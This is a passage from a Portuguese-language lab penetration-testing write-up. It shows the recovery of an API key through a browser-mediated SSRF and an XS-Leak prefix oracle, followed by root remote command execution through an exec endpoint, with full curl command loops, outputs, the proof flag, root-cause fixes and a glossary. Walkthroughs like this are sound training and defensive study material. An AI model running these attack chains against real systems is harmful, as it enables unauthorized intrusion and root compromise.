O mesmo comando foi realmente repetido, alterando apenas `p` para o prefixo confirmado na rodada anterior. Exemplo da segunda rodada:

```bash
curl -sS --max-time 15 -X POST http://192.168.178.135:3000/open-url -H 'Content-Type: application/json' --data '{"url":"http://192.168.45.240:8080/xs-oracle.html?p=7"}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `p=7` | Fixa o prefixo já confirmado | Testa `70` a `79` na próxima posição |
| Demais parâmetros | Iguais à fase anterior | A única mudança intencional é o prefixo |

### Saídas obtidas

| Prefixo de entrada | Dígito com `load` | Novo prefixo |
|---|---:|---|
| vazio | 7 | `7` |
| `7` | 4 | `74` |
| `74` | 1 | `741` |
| `741` | 8 | `7418` |
| `7418` | 2 | `74182` |
| `74182` | 7 | `741827` |
| `741827` | 0 | `7418270` |
| `7418270` | 8 | `74182708` |
| `74182708` | 6 | `741827086` |
| `741827086` | 9 | `7418270869` |

### Como repetir cada rodada sem se perder

1. Mantenha o servidor Python visível em um terminal.
2. No comando de `/open-url`, coloque em `p=` exatamente o valor da coluna **Novo prefixo** da rodada anterior.
3. Aguarde a linha `/oracle?data=` aparecer no terminal do servidor.
4. Procure o único objeto com `"event":"load"`; o campo `digit` ao lado é o próximo dígito.
5. Acrescente esse dígito ao prefixo e repita.
6. Teste periodicamente o prefixo em `/run-cmd`. Um prefixo pode produzir `load` em `/search-key` e ainda retornar `401` em `/run-cmd`, pois `/run-cmd` exige igualdade completa.

O critério de parada não foi “cheguei a uma quantidade que parece comum”. O critério foi a transição verificável de `401 Unauthorized` para `200 OK` em `/run-cmd`. Foi isso que impediu aceitar incorretamente os oito primeiros dígitos.

### Falha intermediária importante

Após oito dígitos, foi tentada a chave incompleta:

```bash
curl -i -sS --max-time 15 -X POST http://192.168.178.135:3000/run-cmd -H 'Content-Type: application/json' -H 'x-api-key: 74182708' --data '{"cmd":"id"}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i` | Mostra status e cabeçalhos | Confirma se o prefixo já era a chave completa |
| `x-api-key: 74182708` | Envia os oito dígitos encontrados | Teste explícito de completude |
| `cmd: id` | Solicita identidade do processo | Comando somente de leitura |

```text
HTTP/1.1 401 Unauthorized
Content-Length: 12

Unauthorized
```

### Por quê / decisão

**Hipótese:** oito dígitos poderiam ser o comprimento total.

**Resultado:** `/run-cmd` respondeu `401`.

**Decisão:** continuar o oráculo; as duas rodadas seguintes revelaram `6` e `9`, formando `7418270869`.

## Fase 8 — RCE e prova de root

### Pensamento ofensivo

**Observação:** a chave completa mudou a resposta de `401` para `200` e `id` revelou UID 0. **Restrição operacional:** o objetivo era demonstrar impacto e obter a prova sem persistência ou alterações destrutivas. **Pergunta ofensiva:** quais comandos mínimos confirmam contexto, localizam a prova e explicam a causa-raiz? **Decisão:** executar somente `pwd`, `ls`, `find`, `cat` e leitura do código, preservando cada requisição e saída.

### Validar a chave completa

**Objetivo:** usar curl para confirmar acesso autorizado ao recurso protegido sem abrir shell interativo.

```bash
curl -i -sS --max-time 15 -X POST http://192.168.178.135:3000/run-cmd -H 'Content-Type: application/json' -H 'x-api-key: 7418270869' --data '{"cmd":"id"}'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `x-api-key: 7418270869` | Envia a chave completa recuperada | Satisfaz a comparação exata |
| `cmd: id` | Executa `id` no host | Demonstra usuário e grupos sem alteração de estado |
| `-i` | Inclui o status | Prova a transição de `401` para `200` |

```text
HTTP/1.1 200 OK
Content-Length: 39

uid=0(root) gid=0(root) groups=0(root)
```

### Onde os próximos comandos realmente executam

Há dois shells envolvidos:

```text
Shell do atacante
  └─ executa curl e jq
       └─ envia JSON para POST /run-cmd
            └─ Express extrai o campo cmd
                 └─ exec(cmd) inicia um shell no alvo como root
```

Portanto, `find /`, `cat /root/proof.txt`, `pwd` e `sed` são **payloads destinados ao alvo**. Se forem colados sozinhos no terminal atacante, examinarão a máquina errada. O comando realmente executado para transportar os três primeiros payloads foi:

**Objetivo:** montar JSON de forma segura, enviar cada comando a `/run-cmd` e preservar a saída localmente.

```bash
for cmd in 'pwd' 'ls -la' 'find / -maxdepth 4 -type f \( -iname "*flag*" -o -iname "proof.txt" -o -iname "local.txt" \) 2>/dev/null'; do echo "COMMAND=$cmd"; curl -sS --max-time 25 -X POST http://192.168.178.135:3000/run-cmd -H 'Content-Type: application/json' -H 'x-api-key: 7418270869' --data "$(jq -nc --arg cmd "$cmd" '{cmd:$cmd}')"; echo; done | tee /root/lab-192.168.178.135/postexploit-enum.txt
```

| Elemento/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `for cmd in` seguido da lista | Percorre três strings de comando | Executa enumeração em ordem previsível |
| Aspas simples em cada payload | Preservam espaços, curingas e redirecionamentos como uma única string | Impedem o shell atacante de executar partes do payload antes do envio |
| `do` e `done` | Delimitam o corpo repetido | Aplicam o mesmo transporte HTTP a cada payload |
| `echo "COMMAND=$cmd"` | Imprime qual payload está prestes a ser enviado | Mantém saída e comando correlacionados |
| `$cmd` | Expande o valor da rodada atual | Alimenta tanto o rótulo quanto o JSON |
| `curl -sS --max-time 25` | Envia HTTP sem barra de progresso e limita a espera | Comandos como `find` podem demorar mais que `id` |
| `-X POST` | Seleciona POST | É o método da rota `/run-cmd` |
| `-H 'Content-Type: application/json'` | Declara corpo JSON | Faz o body parser interpretar o campo `cmd` |
| `-H 'x-api-key: 7418270869'` | Envia a chave recuperada | Autoriza a execução |
| `$()` | Executa primeiro o comando interno e usa sua saída como argumento | Insere o JSON produzido pelo `jq` em `--data` |
| `jq -n` | Cria JSON sem ler entrada | Começa um objeto novo |
| `jq -c` | Produz JSON compacto em uma linha | Facilita enviá-lo como corpo HTTP |
| `--arg cmd "$cmd"` | Entrega o payload ao jq como string, com escaping automático | Preserva aspas e barras sem formar JSON inválido |
| `'{cmd:$cmd}'` | Cria objeto com propriedade `cmd` | Produz exatamente o formato esperado pelo Express |
| `;` | Separa ações sequenciais dentro do laço | Rotula, envia, quebra linha e avança |
| `| tee arquivo` | Mostra a saída no terminal e também a grava | Preserva evidência sem esconder o resultado do operador |

Exemplo do JSON produzido para a primeira rodada:

```json
{"cmd":"pwd"}
```

### Primeiras saídas do alvo: diretório e arquivos

**Payloads executados no alvo pelo primeiro laço — não executar isoladamente no atacante:**

```bash
pwd
ls -la
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `pwd` | Mostra o diretório atual do processo remoto | Revela onde a aplicação foi iniciada |
| `ls -la` | Lista inclusive entradas ocultas em formato longo | Enumera o conteúdo da aplicação |
| `-l` | Usa formato detalhado | Mostra tipos, donos e tamanhos |
| `-a` | Inclui entradas ocultas | Evita ignorar configurações iniciadas por ponto |

```text
/app
total 92
drwxr-xr-x   4 root root  4096 May 11 13:34 .
drwxr-xr-x  24 root root  4096 Jul 21  2025 ..
-rw-r--r--   1 root root  1753 May 11 13:34 app.js
drwxr-xr-x 160 root root  4096 Jul 21  2025 node_modules
-rw-r--r--   1 root root   109 May 31  2025 package.json
-rw-r--r--   1 root root 67185 Jul 21  2025 package-lock.json
drwxr-xr-x   2 root root  4096 Jul 21  2025 static
```

`pwd` estabeleceu `/app` como diretório de trabalho. Somente depois o `ls` forneceu a origem verificável dos caminhos `/app/app.js` e `/app/package.json`, que seriam lidos pelo segundo laço.

### Localizar a prova antes de lê-la

**Objetivo:** usar `find` pelo endpoint RCE para descobrir o caminho real da prova; isso evita supor um nome mágico.

**Payload executado no alvo pelo laço anterior — não executar isoladamente no atacante:**

```bash
find / -maxdepth 4 -type f \( -iname "*flag*" -o -iname "proof.txt" -o -iname "local.txt" \) 2>/dev/null
```

Este comando foi enviado no campo JSON `cmd` de `/run-cmd` com o cabeçalho válido.

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `find /` | Inicia busca na raiz | Procura provas em locais privilegiados |
| `-maxdepth 4` | Limita profundidade | Reduz custo e volume |
| `-type f` | Seleciona arquivos | Flags são arquivos regulares neste laboratório |
| `\(` e `\)` | Agrupam condições e escapam os parênteses do shell | Aplicam as alternativas como um bloco |
| `-iname` | Compara nome sem diferenciar maiúsculas | Aceita variações de nomes |
| `*` | Curinga expandido pelo próprio `find` porque está entre aspas | Localiza nomes que contêm `flag` |
| `-o` | OU lógico do `find` | Aceita qualquer um dos três padrões |
| `2>/dev/null` | Descarta erros de acesso | Mantém apenas caminhos úteis |

```text
/proc/sys/kernel/acpi_video_flags
/proc/kpageflags
/usr/include/linux/tty_flags.h
/usr/include/linux/kernel-page-flags.h
/root/proof.txt
```

Depois que `find` revelou `/root/proof.txt` e `ls` revelou `/app/app.js`, estes payloads foram transportados por um segundo laço realmente executado:

```bash
for cmd in 'cat /root/proof.txt' 'sed -n "1,240p" /app/app.js' 'cat /app/package.json'; do echo "COMMAND=$cmd"; curl -sS --max-time 20 -X POST http://192.168.178.135:3000/run-cmd -H 'Content-Type: application/json' -H 'x-api-key: 7418270869' --data "$(jq -nc --arg cmd "$cmd" '{cmd:$cmd}')"; echo; done | tee /root/lab-192.168.178.135/proof-and-source.txt
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| Lista de três payloads | Lê prova, fonte e dependências | Confirma impacto e causa-raiz depois da descoberta dos caminhos |
| `--max-time 20` | Limita cada POST a vinte segundos | Esses comandos são de leitura e devem terminar rapidamente |
| `jq -nc --arg cmd "$cmd"` | Escapa o payload e cria JSON compacto | Evita quebrar as aspas de `sed` e os caminhos |
| `$()` | Substitui a construção pelo JSON gerado | Entrega o resultado ao `--data` do curl |
| `| tee /root/lab-192.168.178.135/proof-and-source.txt` | Duplica a saída para terminal e arquivo | Preserva prova e fonte coletadas |
| Demais elementos | Iguais ao laço anterior | Reutilizam o mesmo transporte autenticado |

### Ler a prova descoberta

**Objetivo:** ler somente o arquivo que o `find` anterior revelou.

**Payload executado no alvo pelo segundo laço — não executar isoladamente no atacante:**

```bash
cat /root/proof.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `cat` | Envia o conteúdo do arquivo à saída padrão | Recupera a prova pelo RCE |
| `/root/proof.txt` | Caminho encontrado no passo anterior | Evita adivinhar o local |

```text
a6519c7577189d458141bc2851bf40e7
```

### Confirmar a implementação

```bash
sed -n "1,240p" /app/app.js
```

O `sed` acima é o payload executado no alvo pelo segundo laço; o comando completo de transporte é o `curl` mostrado antes da leitura da prova.

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sed` | Processa texto por linhas | Exibe o arquivo sem modificá-lo |
| `-n` | Suprime impressão automática | Somente a faixa pedida é exibida |
| `"1,240p"` | Imprime linhas 1 a 240 | O `ls` mostrou arquivo pequeno de 1.753 bytes |
| `/app/app.js` | Arquivo revelado pelo `ls` | Confirma a causa-raiz após a exploração |

> Saída truncada — a real é maior. Estes são os trechos literais relevantes.

```javascript
const API_KEY = Array.from({ length: 10 }, () => Math.floor(Math.random() * 10)).join('');

app.post('/open-url', async (req, res) => {
  const { url } = req.body
  const browser = await puppeteer.launch({ executablePath: '/snap/bin/chromium', args: [ '--disable-gpu', '--disable-setuid-sandbox', '--no-sandbox', '--no-zygote' ] })
  const page = await browser.newPage()
  await page.goto(url)
})

app.post('/run-cmd', (req, res) => {
  const key = req.headers['x-api-key']
  const { cmd } = req.body
  if (key !== API_KEY) return res.status(401).send('Unauthorized')
  exec(cmd, (err, stdout, stderr) => {
    if (err) return res.status(500).send(stderr)
    res.send(stdout)
  })
})

app.get('/search-key/:prefix', (req, res) => {
  const ip = req.ip.replace('::ffff:', '')
  if (ip !== '127.0.0.1' && ip !== '::1')
    return res.status(403).send('Forbidden')
  const prefix = req.params.prefix
  if (API_KEY.startsWith(prefix))
    return res.sendStatus(200)
  else (API_KEY.includes(prefix))
    return res.sendStatus(404)
})
```

### O que observar

O código confirma os dez dígitos, a comparação exata em `/run-cmd`, a execução direta de `cmd`, o filtro de IP em `/search-key` e a ausência de restrição de destino em `/open-url`. O processo roda como root, convertendo a falha de controle de acesso em RCE privilegiada.

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Impacto observado | Correção recomendada |
|---|---|---|---|
| SSRF mediada por navegador | `/open-url` aceita qualquer URL e permite loopback | Acesso a rota exclusiva de localhost | Remover o recurso ou usar allowlist de esquemas, hosts e portas; resolver e bloquear loopback, redes privadas e redirecionamentos |
| XS-Leak por status | `200` para prefixo correto e `404` para incorreto | Um bit de informação por candidato via `load/error` | Responder com status, tamanho e tempo uniformes; não oferecer busca por prefixo de segredo |
| Autorização baseada em IP | Confiança em `req.ip` como fronteira de segurança | Puppeteer local satisfaz a regra | Usar autenticação forte independente da origem de rede |
| Chave fraca e enumerável | Apenas dez dígitos e oráculo `startsWith` | Recuperação em até 100 consultas úteis | Gerar token criptograficamente aleatório de alta entropia; armazenar hash e aplicar rotação |
| Injeção de comando | `exec(cmd)` recebe entrada do cliente | Execução arbitrária como root | Remover shell; implementar allowlist de operações e usar APIs com argumentos separados |
| Privilégio excessivo | Processo Node.js executa como root | Leitura de `/root/proof.txt` | Executar como usuário dedicado, aplicar isolamento e mínimo privilégio |

## Troubleshooting

| Sintoma real | Causa | Correção aplicada |
|---|---|---|
| `403 Forbidden` em `/search-key/1` | Requisição veio do IP externo | A rota passou a ser acessada pelo Chromium em `127.0.0.1` |
| `401 Unauthorized` com chave `1` | Cabeçalho não correspondia à chave | Construção do oráculo de prefixo |
| Porta 8000 em uso | Outro servidor Python já estava escutando | Uso de 8080 sem matar o processo existente |
| Tempos perto de 1 segundo | `/open-url` ocultava o status interno e introduzia custo fixo | Medição dentro do navegador e, depois, troca para `load/error` |
| Inferência temporal inicial apontou `1` | Ruído maior que o sinal | Resultado descartado; o evento determinístico revelou `7` |
| `401` com `74182708` | Era prefixo válido, não chave completa | Continuação até os dez dígitos confirmados pelo código |

## Limpeza

Nenhum arquivo foi gravado no alvo, nenhuma persistência foi criada e nenhuma configuração foi alterada. No atacante, os artefatos ficaram em `/root/lab-192.168.178.135/`. O servidor Python de 8080 foi usado apenas para entrega e callbacks durante o laboratório e foi encerrado com `Ctrl+C` após a coleta.

## Cadeia de exploração

```text
Nmap → Express :3000
  → HTML revela /open-url, /search-key/:prefix e /run-cmd
  → acesso direto ao oráculo = 403
  → Puppeteer acessa 127.0.0.1
  → página atacante testa scripts cross-origin
  → load = prefixo válido; error = inválido
  → 7-4-1-8-2-7-0-8-6-9
  → x-api-key: 7418270869
  → /run-cmd {"cmd":"id"}
  → uid=0(root)
  → /root/proof.txt
  → a6519c7577189d458141bc2851bf40e7
```

## Glossário

| Termo | Explicação |
|---|---|
| API | Interface exposta por rotas e parâmetros para comunicação entre programas |
| allowlist | Lista explícita do que é permitido; todo o restante é bloqueado |
| body parser | Componente que transforma o corpo HTTP, como JSON, em objeto da aplicação |
| callback | Requisição de retorno usada para entregar um resultado ao atacante |
| Chromium | Navegador automatizado iniciado pelo alvo |
| COMMAND | Rótulo impresso pelo laço local para associar cada payload à sua saída |
| CORS | Política de cabeçalhos que controla leitura cross-origin por JavaScript; não corrige SSRF sozinho |
| CUPS | Serviço de impressão encontrado na porta 631 |
| DOM | Representação em objetos dos elementos HTML da página |
| endpoint | Rota HTTP com comportamento específico |
| Express | Framework web usado pela aplicação Node.js |
| fingerprinting | Identificação de produto, protocolo e versão por respostas observáveis |
| GET | Método HTTP usado para solicitar um recurso sem corpo de comando |
| GNU | Projeto que fornece vários utilitários de linha de comando usados no Linux |
| HTML | Linguagem de marcação que estrutura a página e seus subrecursos |
| HTTP | Protocolo de requisição e resposta usado pelo aplicativo |
| ICMP | Protocolo de controle de rede frequentemente usado por ping |
| IP | Endereço lógico de um host ou origem de conexão |
| IPP | Protocolo de impressão servido pelo CUPS |
| JSON | Formato estruturado usado nos corpos POST |
| jq | Ferramenta que constrói e transforma JSON com escaping correto |
| loopback | Interface local, normalmente `127.0.0.1`, que aponta para o próprio host |
| mínimo privilégio | Princípio de conceder somente as permissões indispensáveis |
| Node.js | Runtime JavaScript do servidor |
| NSE | Motor de scripts do Nmap usado para enumeração |
| oráculo | Mecanismo que responde a uma pergunta sobre um segredo e permite inferi-lo |
| PORT | Cabeçalho de coluna do Nmap que identifica o número da porta examinada |
| POST | Método HTTP usado para enviar o JSON aos endpoints do aplicativo |
| prefixo | Parte inicial de uma sequência; cada prefixo correto revelou um novo dígito |
| percent-encoding | Representação de bytes em URLs por sequências como `%7B` e `%22` |
| Promise | Objeto JavaScript que representa uma operação assíncrona futura |
| Puppeteer | Biblioteca que automatiza Chromium |
| RCE | Execução remota de comandos ou código no alvo |
| root | Conta administrativa máxima em Linux, UID 0 |
| SOP | Same-Origin Policy, barreira do navegador contra leitura entre origens diferentes |
| SSH | Serviço de acesso remoto encontrado na porta 22 |
| SSRF | Requisição induzida pelo atacante e executada do lado do servidor |
| STATE | Cabeçalho do Nmap que indica se uma porta está aberta, fechada ou filtrada |
| status HTTP | Código como 200, 401, 403 ou 404 que descreve o resultado da requisição |
| subrecurso | Recurso carregado dentro de uma página, como script ou imagem |
| SERVICE | Cabeçalho do Nmap que apresenta o serviço inferido para uma porta |
| shell | Interpretador que analisa comandos, aspas, variáveis e redirecionamentos |
| TCP | Protocolo de transporte orientado a conexão usado pelas portas examinadas |
| timing | Inferência baseada em diferenças de duração |
| token | Valor secreto usado para autenticação |
| UID | Número que identifica um usuário Unix; UID 0 corresponde a root |
| UNKNOWN | Estado de interface mostrado por `ip` quando não há estado operacional convencional disponível |
| URL | Endereço com esquema, host, porta, caminho e parâmetros |
| VERSION | Cabeçalho do Nmap que apresenta produto e versão detectados |
| VPN | Túnel de rede usado para alcançar o laboratório |
| XML | Formato estruturado em que o Nmap também salvou os resultados |
| XS-Leak | Vazamento cross-site que infere dados por efeitos laterais do navegador |
| YAML | Formato usado no frontmatter da nota Obsidian |

## Checklist final

- [x] Varrer todas as portas antes de assumir onde está o HTTP.
- [x] Ler o JavaScript cliente: ele pode revelar rotas, métodos, campos e cabeçalhos.
- [x] Comparar `401`, `403` e `404`; cada status representa uma decisão diferente.
- [x] Tratar buscadores de URL como possíveis SSRF, especialmente quando usam navegador headless.
- [x] Lembrar que SOP bloqueia leitura, mas não elimina eventos, cache e tempo.
- [x] Calibrar várias amostras antes de confiar em timing.
- [x] Preferir um oráculo determinístico quando o sinal temporal se sobrepõe ao ruído.
- [x] Validar a chave no endpoint final; prefixo válido não significa segredo completo.
- [x] Descobrir caminhos de flags com `find` ou `ls` antes de usar `cat`.
- [x] Confirmar o privilégio com `id` e evitar mudanças destrutivas desnecessárias.
- [x] Descobrir o IP de callback pela rota até o alvo, sem adivinhar a interface.
- [x] Mostrar criação, conteúdo, verificação, serviço e acionamento de cada artefato.
- [x] Exibir callback bruto antes de decodificar ou interpretar.
- [x] Distinguir comandos do atacante de payloads executados remotamente.
- [x] Mostrar o transporte HTTP completo antes de apresentar comandos do alvo isoladamente.
- [x] Declarar que timing foi tentado, mas `load/error` foi o XS-Leak que concluiu a cadeia.
- [x] Narrar a pergunta ofensiva que motivou cada mudança de direção.

## Auditoria obrigatória

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios presentes |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Tabela antes da Fase 1 |
| A | A4 Como pensar | ✅ | Fluxo antes dos comandos |
| A | A5 Glossário | ✅ | Seção final incluída |
| A | A6 Checklist | ✅ | Checklist operacional incluído |
| A | A7 Causa-raiz e correção | ✅ | Tabela por vulnerabilidade incluída |
| B | B1 Frases-gatilho | ✅ | Cada decisão possui hipótese, comando/saída e resultado anteriores |
| B | B2 Variáveis de shell | ✅ | IPs/chaves finais são literais; variáveis aparecem somente dentro do laço realmente executado e são explicadas |
| B | B3 Saída truncada | ✅ | Todo recorte está rotulado explicitamente |
| B | B4 Tabelas de parâmetros | ✅ | Comandos novos possuem tabela próxima |
| B | B5 Caminhos sem descoberta | ✅ | `find` precede `cat`; `pwd`/`ls` precedem leitura de `app.js` |
| B | B6 Scripts externos | ✅ | Script dependente incluído integralmente |
| B | B7 Comandos destrutivos | ✅ | Nenhum comando destrutivo incluído |
| B | B8 Fontes externas | ✅ | Nenhuma fonte externa foi usada |
| B | B9 Operadores de shell | ✅ | Laços, redirecionamentos, escapes e curingas explicados |
| B | B10 Payload remoto versus local | ✅ | Fluxo dos dois shells, transporte completo e avisos antes dos payloads |
| B | B11 Callback bruto e decode | ✅ | Log percent-encoded, comando de decode e JSON resultante presentes |
| B | B12 Ciclo dos artefatos | ✅ | Máquina, caminho, conteúdo, verificação, serviço e acionamento documentados |
| B | B13 Técnica pretendida versus final | ✅ | Timing identificado como tentativa; `load/error` como vetor bem-sucedido |
| B | B14 Origem dos valores ambientais | ✅ | `ip route get` justifica `192.168.45.240` e `tun0` |
| C | C1 Termos técnicos | ✅ | Acrônimos e termos do corpo revisados |
| C | C2 Cobertura do glossário | ✅ | Termos relevantes definidos |
| D | D1 Ordem linear | ✅ | Resultados aparecem antes de seu uso |
| D | D2 Prova precedida por descoberta | ✅ | `/root/proof.txt` foi revelado pelo `find` |
| D | D3 Ordem do transporte remoto | ✅ | Primeiro laço e saídas de `pwd`/`ls`/`find` precedem o segundo laço |
| E | E1 Objetivo das ferramentas | ✅ | Nmap, curl, ip, nano didático, Python, jq e find introduzidos com “Objetivo:” |
| E | E2 Pré-requisitos versus uso | ✅ | `ip`, jq, Python e utilitários usados estão declarados e explicados |
| F | F1 Leitor frio | ✅ | Máquina, diretório, interpretador e saída esperada explicitados nos pontos críticos |
| F | F2 Reprodução sequencial | ✅ | IP e arquivos são preparados antes do listener e do acionamento |
| F | F3 Pensamento ofensivo | ✅ | Restrições, perguntas, hipóteses, testes e decisões são narrados |
| F | F4 Comandos explicados | ✅ | Transporte, flags, operadores, encoding e camadas de interpretação cobertos |
